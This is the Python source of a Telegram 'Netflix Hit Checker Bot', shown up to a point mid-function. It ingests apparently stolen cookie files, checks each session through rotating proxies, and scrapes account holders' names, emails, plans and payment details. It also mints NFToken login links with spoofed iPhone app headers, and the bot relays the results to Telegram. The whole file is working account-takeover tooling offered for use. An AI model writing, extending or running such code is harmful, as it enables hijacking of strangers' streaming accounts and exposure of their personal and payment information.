import copy
import html
import json
import os
import queue
import random
import re
import shutil
import string
import sys
import threading
import time
import unicodedata
import uuid
import zipfile
from datetime import datetime, timedelta, timezone
from urllib.parse import quote

import requests
from urllib3.exceptions import InsecureRequestWarning

# ----------------------------------------------------------------------
# Writable storage paths (prevents PermissionError on Render/Docker/VPS)
# ----------------------------------------------------------------------
def _resolve_data_dir():
    candidates = [
        (os.environ.get("BOT_DATA_DIR") or "").strip(),
        (os.environ.get("DATA_DIR") or "").strip(),
        os.path.join(os.getcwd(), "data"),
        "/tmp/netflix_bot_data",
    ]
    for candidate in candidates:
        if not candidate:
            continue
        try:
            os.makedirs(candidate, exist_ok=True)
            probe = os.path.join(candidate, f".write_test_{os.getpid()}")
            with open(probe, "w", encoding="utf-8") as f:
                f.write("ok")
            os.remove(probe)
            return candidate
        except Exception:
            continue
    return "/tmp"

DATA_DIR = _resolve_data_dir()
RESULTS_DIR = os.path.join(DATA_DIR, "Results")
WORK_DIR = os.path.join(DATA_DIR, "work")
COOKIES_DIR = os.path.join(DATA_DIR, "cookies")
FAILED_DIR = os.path.join(DATA_DIR, "failed")
BROKEN_DIR = os.path.join(DATA_DIR, "broken")
BOT_CACHE_FILE = os.path.join(RESULTS_DIR, "bot_hits_cache.json")
PROXY_FILE = os.path.join(DATA_DIR, "proxy.txt")

# ----------------------------------------------------------------------
# Configuration (JSON based)
# ----------------------------------------------------------------------
DEFAULT_CONFIG = {
    "txt_fields": {
        "name": True,
        "email": False,
        "max_streams": True,
        "plan_price": True,
        "plan": True,
        "country": True,
        "member_since": True,
        "next_billing": True,
        "extra_members": True,
        "payment_method": True,
        "card": False,
        "phone": False,
        "quality": True,
        "hold_status": True,
        "email_verified": False,
        "membership_status": False,
        "profiles": True,
        "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {
        "telegram": {
            "enabled": True,
            "bot_token": "",
            "chat_id": "",
            "mode": "full",
            "plans": "premium",
        }
    },
    "display": {"mode": "simple"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {
        "request_timeout_seconds": 15,
        "fallback_account_page": False,
        "retry_incomplete_info": False,
        "nftoken_for_free": False,
    },
}

USER_SETUP_CONFIG = {
    "txt_fields": {
        "name": True, "email": True, "max_streams": True, "plan_price": True,
        "plan": True, "country": True, "member_since": True, "next_billing": True,
        "extra_members": True, "payment_method": True, "card": False, "phone": False,
        "quality": True, "hold_status": True, "email_verified": False,
        "membership_status": True, "profiles": True, "user_guid": False,
    },
    "nftoken": "both",
    "add_emojis": "webhook",
    "notifications": {"telegram": {"enabled": False, "bot_token": "", "chat_id": "", "mode": "full", "plans": "premium"}},
    "display": {"mode": "full"},
    "retries": {"error_proxy_attempts": 3, "nftoken_attempts": 1},
    "performance": {"request_timeout_seconds": 15, "fallback_account_page": False, "retry_incomplete_info": False, "nftoken_for_free": False},
}

APP_VERSION = "6.0.0"
LOGIN_REQUIRED_NETFLIX_COOKIES = ("NetflixId",)
OPTIONAL_NETFLIX_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_NETFLIX_COOKIE_NAMES = set(LOGIN_REQUIRED_NETFLIX_COOKIES + OPTIONAL_NETFLIX_COOKIES)
CANONICAL_NETFLIX_COOKIE_NAMES = {name.lower(): name for name in ALL_NETFLIX_COOKIE_NAMES}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

BOT_CACHE = {}
BOT_CACHE_LOCK = threading.Lock()
FILE_IO_LOCK = threading.Lock()

# ----------------------------------------------------------------------
# Safe file helpers (PermissionError resilient)
# ----------------------------------------------------------------------
def safe_makedirs(path):
    if not path:
        return
    try:
        os.makedirs(path, exist_ok=True)
    except PermissionError:
        fallback = os.path.join("/tmp", os.path.basename(path.rstrip("/\\")) or "data")
        os.makedirs(fallback, exist_ok=True)

def safe_write_bytes(path, data):
    with FILE_IO_LOCK:
        parent = os.path.dirname(path) or DATA_DIR
        safe_makedirs(parent)
        tmp_path = os.path.join(parent, f".tmp_{uuid.uuid4().hex}.part")
        try:
            with open(tmp_path, "wb") as f:
                f.write(data)
                f.flush()
                try:
                    os.fsync(f.fileno())
                except OSError:
                    pass
            os.replace(tmp_path, path)
            return path
        except PermissionError:
            try:
                if os.path.exists(tmp_path):
                    os.remove(tmp_path)
            except Exception:
                pass
            fallback_path = os.path.join("/tmp", os.path.basename(path) or "output.bin")
            with open(fallback_path, "wb") as f:
                f.write(data)
            return fallback_path

def safe_remove(path):
    if not path:
        return
    try:
        if os.path.exists(path):
            os.remove(path)
    except PermissionError:
        pass
    except Exception:
        pass

def create_base_folders():
    for folder in (DATA_DIR, RESULTS_DIR, WORK_DIR, COOKIES_DIR, FAILED_DIR, BROKEN_DIR):
        safe_makedirs(folder)
    if not os.path.exists(PROXY_FILE):
        try:
            safe_write_bytes(PROXY_FILE, b"# ip:port\n")
        except Exception:
            pass

def cleanup_stale_temp_files():
    for root in (FAILED_DIR, BROKEN_DIR, WORK_DIR):
        if not os.path.exists(root):
            continue
        for current_root, _, files in os.walk(root):
            for name in files:
                if name.endswith(".part") or name.lower().endswith(".tmp"):
                    safe_remove(os.path.join(current_root, name))

# ----------------------------------------------------------------------
# Cookie & account parsing
# ----------------------------------------------------------------------
def _decode_unicode_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def _decode_hex_escape(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def decode_netflix_value(value):
    if value is None:
        return None
    cleaned = html.unescape(str(value))
    for src, dst in (
        ("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "), ("&nbsp;", " "), ("u00A0", " "),
        ("\\/", "/"), ('\\"', '"'), ("\\n", " "), ("\\t", " "),
    ):
        cleaned = cleaned.replace(src, dst)
    for _ in range(3):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_unicode_escape, cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_hex_escape, cleaned)
        cleaned = re.sub(r"(?<!\\)\bu([0-9a-fA-F]{4})(?![0-9a-fA-F])", _decode_unicode_escape, cleaned)
        cleaned = cleaned.replace("\\\\", "\\")
        if cleaned == prev:
            break
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def canonicalize_netflix_cookie_name(name):
    n = str(name or "").strip()
    return CANONICAL_NETFLIX_COOKIE_NAMES.get(n.lower(), n)

def is_netflix_cookie_entry(domain, name):
    d = str(domain or "").lower()
    return canonicalize_netflix_cookie_name(name) in ALL_NETFLIX_COOKIE_NAMES or "netflix." in d

def has_required_netflix_cookies(cookie_dict):
    if not isinstance(cookie_dict, dict):
        return False
    return all(decode_netflix_value(cookie_dict.get(k)) for k in LOGIN_REQUIRED_NETFLIX_COOKIES)

def split_netscape_cookie_columns(line):
    s = line.strip()
    if not s or (s.startswith("#") and not s.startswith("#HttpOnly_")):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []

def extract_netscape_cookie_entries(raw_text):
    entries = []
    for idx, line in enumerate(raw_text.splitlines()):
        parts = split_netscape_cookie_columns(line)
        if len(parts) < 7:
            continue
        if parts[1].upper() not in ("TRUE", "FALSE") or parts[3].upper() not in ("TRUE", "FALSE"):
            continue
        if not re.match(r"^-?\d+(?:\.\d+)?$", parts[4].strip()):
            continue
        name = canonicalize_netflix_cookie_name(parts[5])
        if is_netflix_cookie_entry(parts[0], name):
            entries.append({
                "domain": parts[0].replace("#HttpOnly_", "", 1),
                "tail_match": parts[1].upper(),
                "path": parts[2] or "/",
                "secure": parts[3].upper(),
                "expires": parts[4].strip() or "0",
                "name": name,
                "value": parts[6],
                "position": idx,
            })
    return entries

def extract_json_cookie_entries(content):
    try:
        data = json.loads(content)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") or data.get("items") or [data]
    if not isinstance(data, list):
        return []
    entries = []
    for idx, c in enumerate(data):
        if not isinstance(c, dict):
            continue
        name = canonicalize_netflix_cookie_name(c.get("name", ""))
        domain = str(c.get("domain", ""))
        if is_netflix_cookie_entry(domain, name):
            entries.append({
                "domain": domain,
                "tail_match": "TRUE" if domain.startswith(".") else "FALSE",
                "path": c.get("path", "/"),
                "secure": "TRUE" if c.get("secure", False) else "FALSE",
                "expires": str(c.get("expirationDate", c.get("expiration", 0))),
                "name": name,
                "value": str(c.get("value", "")),
                "position": idx,
            })
    return entries

def extract_raw_cookie_entries(raw_text):
    pattern = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_NETFLIX_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.IGNORECASE,
    )
    entries = []
    for idx, m in enumerate(pattern.finditer(raw_text)):
        name = canonicalize_netflix_cookie_name(m.group("name"))
        val = m.group("value")
        if len(val) >= 2 and val[0] == val[-1] and val[0] in {"'", '"'}:
            val = val[1:-1]
        else:
            val = val.rstrip(",")
        entries.append({
            "domain": ".netflix.com", "tail_match": "TRUE", "path": "/",
            "secure": "TRUE" if name == "SecureNetflixId" else "FALSE",
            "expires": "0", "name": name, "value": val, "position": idx,
        })
    return entries

def cookies_dict_from_netscape(netscape_text):
    out = {}
    for line in netscape_text.splitlines():
        parts = split_netscape_cookie_columns(line)
        if len(parts) >= 7:
            name = canonicalize_netflix_cookie_name(parts[5])
            if is_netflix_cookie_entry(parts[0], name):
                out[name] = parts[6]
    return out

def build_cookie_bundles_from_entries(entries):
    if not entries:
        return []
    by_name = {}
    for e in entries:
        if e.get("name"):
            by_name.setdefault(e["name"], []).append(e)
    if not by_name:
        return []
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for i in range(count):
        selected = []
        for items in by_name.values():
            if i < len(items):
                selected.append(items[i])
            elif len(items) == 1:
                selected.append(items[0])
        if not selected:
            continue
        selected.sort(key=lambda x: x.get("position", 0))
        txt = "\n".join(
            f"{e['domain']}\t{e['tail_match']}\t{e['path']}\t{e['secure']}\t{e['expires']}\t{e['name']}\t{e['value']}"
            for e in selected
        )
        bundles.append({"index": i + 1, "total": count, "netscape_text": txt, "cookies": cookies_dict_from_netscape(txt)})
    return bundles

def extract_netflix_cookie_bundles(content):
    for fn in (extract_json_cookie_entries, extract_netscape_cookie_entries, extract_raw_cookie_entries):
        bundles = build_cookie_bundles_from_entries(fn(content))
        if bundles:
            return bundles
    return []

def extract_first_match(text, patterns, flags=0):
    for p in patterns:
        m = re.search(p, text, flags)
        if m:
            return decode_netflix_value(m.group(1))
    return None

def parse_boolean_value(val):
    if isinstance(val, bool):
        return val
    if isinstance(val, (int, float)):
        return bool(val) if val in (0, 1) else None
    cleaned = decode_netflix_value(val)
    if not cleaned:
        return None
    low = cleaned.strip().lower()
    return True if low in {"true", "yes", "1", "on"} else (False if low in {"false", "no", "0", "off"} else None)

def extract_profile_names(text):
    names = []
    for p in (r'"profileName"\s*:\s*"([^"]+)"', r'"name"\s*:\s*"([^"]+)"'):
        for found in re.findall(p, text):
            d = decode_netflix_value(found)
            if d and d not in names and len(d) <= 40:
                names.append(d)
    return ", ".join(names[:8]) if names else None

def extract_info(response_text):
    info = {
        "accountOwnerName": extract_first_match(response_text, [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"firstName"\s*:\s*"([^"]+)"']),
        "email": extract_first_match(response_text, [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"', r'"loginId"\s*:\s*"([^"]+)"']),
        "countryOfSignup": extract_first_match(response_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
        "memberSince": extract_first_match(response_text, [r'"memberSince"\s*:\s*"([^"]+)"']),
        "nextBillingDate": extract_first_match(response_text, [r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "userGuid": extract_first_match(response_text, [r'"userGuid"\s*:\s*"([^"]+)"']),
        "membershipStatus": extract_first_match(response_text, [r'"membershipStatus"\s*:\s*"([^"]+)"']),
        "maxStreams": extract_first_match(response_text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": extract_first_match(response_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": extract_first_match(response_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"']),
        "paymentMethodType": extract_first_match(response_text, [r'"paymentMethodType"\s*:\s*"([^"]+)"', r'"paymentMethod"\s*:\s*"([^"]+)"']),
        "maskedCard": extract_first_match(response_text, [r'"maskedCard"\s*:\s*"([^"]+)"', r'"paymentMethodLast4"\s*:\s*"([^"]+)"']),
        "phoneNumber": extract_first_match(response_text, [r'"phoneNumber"\s*:\s*"([^"]+)"']),
        "videoQuality": extract_first_match(response_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"([^"]+)"']),
        "holdStatus": "Yes" if parse_boolean_value(extract_first_match(response_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)'])) else "No",
        "emailVerified": "Yes" if parse_boolean_value(extract_first_match(response_text, [r'"emailVerified"\s*:\s*(true|false)'])) else "No",
        "profilesDisplay": extract_profile_names(response_text),
    }
    return info

def normalize_plan_key(plan_name):
    if not plan_name:
        return "unknown"
    s = "".join(ch for ch in unicodedata.normalize("NFKD", plan_name) if not unicodedata.combining(ch))
    return re.sub(r"[^\w]+", "_", s.lower(), flags=re.UNICODE).strip("_") or "unknown"

def derive_plan_info(info, is_subscribed):
    raw_plan = decode_netflix_value((info or {}).get("localizedPlanName"))
    if not is_subscribed and not raw_plan:
        return "free", "Free"
    norm = normalize_plan_key(raw_plan) if raw_plan else ""
    if "premium" in norm or "4k" in norm or "uhd" in norm:
        return "premium", "Premium"
    if "standard" in norm and "ad" in norm:
        return "standard_with_ads", "Standard With Ads"
    if "standard" in norm:
        return "standard", "Standard"
    if "basic" in norm:
        return "basic", "Basic"
    if "mobile" in norm:
        return "mobile", "Mobile"
    return (norm or "unknown"), (raw_plan or "Unknown")

def is_subscribed_account(info):
    return normalize_plan_key((info or {}).get("membershipStatus")) == "current_member"

def parse_localized_date(cleaned):
    if not cleaned:
        return None
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S", "%Y-%m-%dT%H:%M:%S.%f"):
        try:
            return datetime.strptime(cleaned[:19], fmt[:19])
        except Exception:
            continue
    try:
        return datetime.fromisoformat(cleaned.replace("Z", "+00:00"))
    except Exception:
        return None

def is_active_subscription(info):
    next_billing = (info or {}).get("nextBillingDate")
    if not next_billing:
        return False
    parsed = parse_localized_date(next_billing)
    return parsed.date() > datetime.now().date() if parsed else False

def get_nftoken_expiry_utc(expires=None):
    if isinstance(expires, (int, float)):
        ts = int(expires)
        if len(str(abs(ts))) == 13:
            ts //= 1000
        return datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
    return (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")

def create_nftoken(cookie_dict, attempts=1):
    netflix_id = decode_netflix_value((cookie_dict or {}).get("NetflixId"))
    if not netflix_id:
        return None, "Missing NetflixId"
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={netflix_id}"
    for _ in range(max(1, int(attempts or 1))):
        try:
            resp = requests.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=30, verify=False)
            if resp.status_code != 200:
                continue
            data = resp.json()
            token_data = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
            token = decode_netflix_value(token_data.get("token"))
            if token:
                return {"token": token, "expires_at_utc": get_nftoken_expiry_utc(token_data.get("expires"))}, None
        except Exception:
            continue
    return None, "NFToken API error"

def load_proxies():
    proxies = []
    if not os.path.exists(PROXY_FILE):
        return proxies
    try:
        with open(PROXY_FILE, "r", encoding="utf-8") as f:
            for line in f:
                s = line.strip()
                if not s or s.startswith("#"):
                    continue
                if "://" not in s and re.match(r"^[^:\s]+:\d+$", s):
                    s = f"http://{s}"
                proxies.append({"http": s, "https": s})
    except Exception:
        pass
    return proxies

def get_account_page(session, proxy=None, request_timeout=15):
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    resp = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=request_timeout)
    if resp.status_code == 200 and resp.text:
        return resp.text, resp.status_code, extract_info(resp.text)
    return resp.text, resp.status_code, None

def get_cookie_tasks_from_source(source_path):
    tasks = []
    if os.path.isfile(source_path):
        try:
            with open(source_path, "r", encoding="utf-8", errors="ignore") as f:
                bundles = extract_netflix_cookie_bundles(f.read())
            for b in bundles:
                tasks.append({"kind": "bundle", "cookie_file": os.path.basename(source_path), "bundle": b})
        except Exception:
            pass
    elif os.path.isdir(source_path):
        for root, _, files in os.walk(source_path):
            for fname in sorted(files):
                if not fname.lower().endswith((".txt", ".json")):
                    continue
                path = os.path.join(root, fname)
                try:
                    with open(path, "r", encoding="utf-8", errors="ignore") as f:
                        bundles = extract_netflix_cookie_bundles(f.read())
                    for b in bundles:
                        tasks.append({"kind": "bundle", "cookie_file": fname, "bundle": b})
                except Exception:
                    continue
    return tasks

# ----------------------------------------------------------------------
# Cache management
# ----------------------------------------------------------------------
def load_bot_cache():
    global BOT_CACHE
    try:
        if os.path.exists(BOT_CACHE_FILE):
            with open(BOT_CACHE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, dict):
                with BOT_CACHE_LOCK:
                    BOT_CACHE = data
    except Exception:
        pass

def save_bot_cache():
    with BOT_CACHE_LOCK:
        payload = json.dumps(BOT_CACHE, ensure_ascii=False).encode("utf-8")
    try:
        safe_write_bytes(BOT_CACHE_FILE, payload)
    except Exception:
        pass

def clear_old_bot_cache():
    with BOT_CACHE_LOCK:
        BOT_CACHE.clear()
    safe_remove(BOT_CACHE_FILE)

# ----------------------------------------------------------------------
# Telegram Bot UI (10 hits per page + Previous / Next buttons)
# ----------------------------------------------------------------------
def get_admin_ids():
    raw = (os.environ.get("ADMIN_IDS") or "").strip()
    if not raw:
        return set()
    return {int(p.strip()) for p in re.split(r"[,\s;]+", raw) if p.strip().isdigit()}

def is_admin(user_id):
    admins = get_admin_ids()
    return True if not admins else (user_id in admins)

def _escape_html(text):
    return str(text).replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")

def tg_api(token, method, payload=None, files=None, timeout=35):
    url = f"https://api.telegram.org/bot{token}/{method}"
    try:
        if files:
            r = requests.post(url, data=payload or {}, files=files, timeout=timeout)
        else:
            r = requests.post(url, json=payload or {}, timeout=timeout)
        return r.json()
    except Exception:
        return {"ok": False}

def tg_edit_message(token, chat_id, message_id, text, reply_markup=None):
    payload = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
    tg_api(token, "editMessageText", payload)

def register_bot_commands(token):
    tg_api(token, "setMyCommands", {
        "commands": [
            {"command": "start", "description": "Welcome menu & clear old cache"},
            {"command": "hits", "description": "Load cached active hits (10/page)"},
            {"command": "clearcache", "description": "Remove old bot hit cache (Admin)"},
        ]
    })

def build_welcome_message():
    return (
        "<b>🎬 Netflix Hit Checker Bot</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "• Send a <b>.txt</b> or <b>.zip</b> cookie file to check account-by-account.\n"
        "• Skips <b>Free</b>, <b>Duplicate</b>, and <b>Expired</b> accounts.\n"
        "• Shows <b>10 accounts per page</b> with Previous / Next buttons.\n"
        "• Select any hit for details + <b>TV / PC / Mobile</b> NFToken login."
    )

def build_welcome_keyboard():
    return {
        "inline_keyboard": [
            [
                {"text": "📦 Load Hits (10/page)", "callback_data": "menu:hits:0"},
                {"text": "🗑️ Clear Cache", "callback_data": "menu:clear"},
            ],
            [
                {"text": "⚙️ Config", "callback_data": "menu:config"},
                {"text": "🔄 Refresh", "callback_data": "menu:home"},
            ],
        ]
    }

def build_hits_selector_keyboard(hit_ids, page=0, page_size=10):
    total = len(hit_ids)
    max_page = max(0, (total - 1) // page_size) if total else 0
    page = max(0, min(page, max_page))
    start = page * page_size
    chunk = hit_ids[start:start + page_size]
    rows = []
    with BOT_CACHE_LOCK:
        for idx, hid in enumerate(chunk, start=start + 1):
            info = (BOT_CACHE.get(hid) or {}).get("info", {})
            email = info.get("email") or "unknown"
            country = info.get("countryOfSignup") or "??"
            _, plan_label = derive_plan_info(info, True)
            label = f"{idx}. {country} | {plan_label} | {email[:20]}"
            rows.append([{"text": label, "callback_data": f"hit:{hid}:{page}"}])
    nav = []
    if page > 0:
        nav.append({"text": "⬅️ Previous", "callback_data": f"menu:hits:{page - 1}"})
    if start + page_size < total:
        nav.append({"text": "Next ➡️", "callback_data": f"menu:hits:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Home", "callback_data": "menu:home"}])
    return {"inline_keyboard": rows}

def build_hit_detail_view(item, return_page=0):
    info = item.get("info", {})
    _, plan_label = derive_plan_info(info, True)
    country = info.get("countryOfSignup") or "UNKNOWN"
    lines = [
        f"👤 Name: {_escape_html(info.get('accountOwnerName') or 'UNKNOWN')}",
        f"📧 Email: {_escape_html(info.get('email') or 'UNKNOWN')}",
        f"🌍 Country: {_escape_html(country)}",
        f"📦 Plan: {_escape_html(plan_label)}",
        f"💰 Price: {_escape_html(info.get('planPrice') or 'N/A')}",
        f"🗓️ Next Billing: {_escape_html(info.get('nextBillingDate') or 'UNKNOWN')}",
        f"🎬 Quality: {_escape_html(info.get('videoQuality') or 'UNKNOWN')}",
        f"📺 Streams: {_escape_html(info.get('maxStreams') or 'UNKNOWN')}",
        f"⏸️ Hold Status: {_escape_html(info.get('holdStatus') or 'No')}",
        f"🎭 Profiles: {_escape_html(info.get('profilesDisplay') or 'None')}",
    ]
    nft_data = item.get("nftoken") or {}
    token = nft_data.get("token")
    buttons = []
    if token:
        buttons.append([
            {"text": "📱 Mobile Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
            {"text": "🖥️ PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"},
        ])
        buttons.append([{"text": "📺 TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}])
        nft_block = (
            f"\n<b>🔑 NFToken:</b> <code>{_escape_html(token)}</code>\n"
            f"<b>⏳ Valid Till (UTC):</b> <code>{_escape_html(nft_data.get('expires_at_utc') or 'N/A')}</code>"
        )
    else:
        nft_block = "\n<b>🔑 NFToken:</b> <code>Unavailable</code>"
    buttons.append([
        {"text": "⬅️ Back to Hits", "callback_data": f"menu:hits:{return_page}"},
        {"text": "🏠 Home", "callback_data": "menu:home"},
    ])
    return f"<b>✨ {_escape_html(plan_label.upper())} HIT DETAILS</b>\n━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + nft_block, {"inline_keyboard": buttons}

def check_cookies_for_telegram(cookie_source, bot_token, chat_id, status_msg_id, num_threads=12):
    create_base_folders()
    cleanup_stale_temp_files()
    tasks = get_cookie_tasks_from_source(cookie_source)
    total = len(tasks)
    if total == 0:
        tg_edit_message(bot_token, chat_id, status_msg_id, "❌ No valid Netflix cookies found in the uploaded file.")
        return

    task_queue = queue.Queue()
    for t in tasks:
        task_queue.put(t)

    counts = {"hits": 0, "skipped_free": 0, "skipped_expired": 0, "skipped_dup": 0, "bad": 0, "errors": 0}
    done_count = [0]
    seen_emails = set()
    seen_lock = threading.Lock()
    stats_lock = threading.Lock()
    stop_event = threading.Event()
    start_time = time.time()
    new_hit_ids = []
    proxies = load_proxies()
    retryable_codes = {403, 429, 500, 502, 503, 504}

    def pick_proxy(used):
        if not proxies:
            return None, None
        avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
        idx = random.choice(avail)
        return proxies[idx], idx

    def render_progress():
        with stats_lock:
            done = done_count[0]
            elapsed = max(0.001, time.time() - start_time)
            cpm = int((done / elapsed) * 60) if done > 0 else 0
            pct = int((done / total) * 100)
            filled = int(14 * pct / 100)
            bar = "█" * filled + "░" * (14 - filled)
            skipped = counts["skipped_free"] + counts["skipped_expired"] + counts["skipped_dup"]
            bad_err = counts["bad"] + counts["errors"]
            text = (
                f"<b>⏳ Checking Accounts...</b>\n"
                f"<code>[{bar}] {pct}%</code> ({done}/{total})\n"
                f"<b>⚡ CPM:</b> <code>{cpm}</code> | <b>🧵 Threads:</b> <code>{num_threads}</code>\n"
                f"<b>✅ Active Hits:</b> <code>{counts['hits']}</code> | "
                f"<b>⏭️ Skipped:</b> <code>{skipped}</code> | "
                f"<b>❌ Bad/Err:</b> <code>{bad_err}</code>"
            )
        tg_edit_message(bot_token, chat_id, status_msg_id, text)

    def worker():
        while not stop_event.is_set():
            try:
                task = task_queue.get_nowait()
            except queue.Empty:
                break
            bundle = task.get("bundle") or {}
            netscape_content = bundle.get("netscape_text", "")
            cookies = bundle.get("cookies") or cookies_dict_from_netscape(netscape_content)
            if not cookies or not has_required_netflix_cookies(cookies):
                with stats_lock:
                    counts["bad"] += 1
                    done_count[0] += 1
                continue
            session = requests.Session()
            session.cookies.update(cookies)
            used_proxies = set()
            response_text = None
            status_code = None
            extracted_info = None
            last_exc = None
            for attempt in range(3):
                proxy, p_idx = pick_proxy(used_proxies)
                if p_idx is not None:
                    used_proxies.add(p_idx)
                try:
                    response_text, status_code, extracted_info = get_account_page(session, proxy, request_timeout=15)
                    if status_code == 200 and response_text:
                        break
                    if status_code in retryable_codes and attempt < 2:
                        continue
                    break
                except Exception as exc:
                    last_exc = exc
            if status_code == 200 and response_text:
                info = extracted_info or extract_info(response_text)
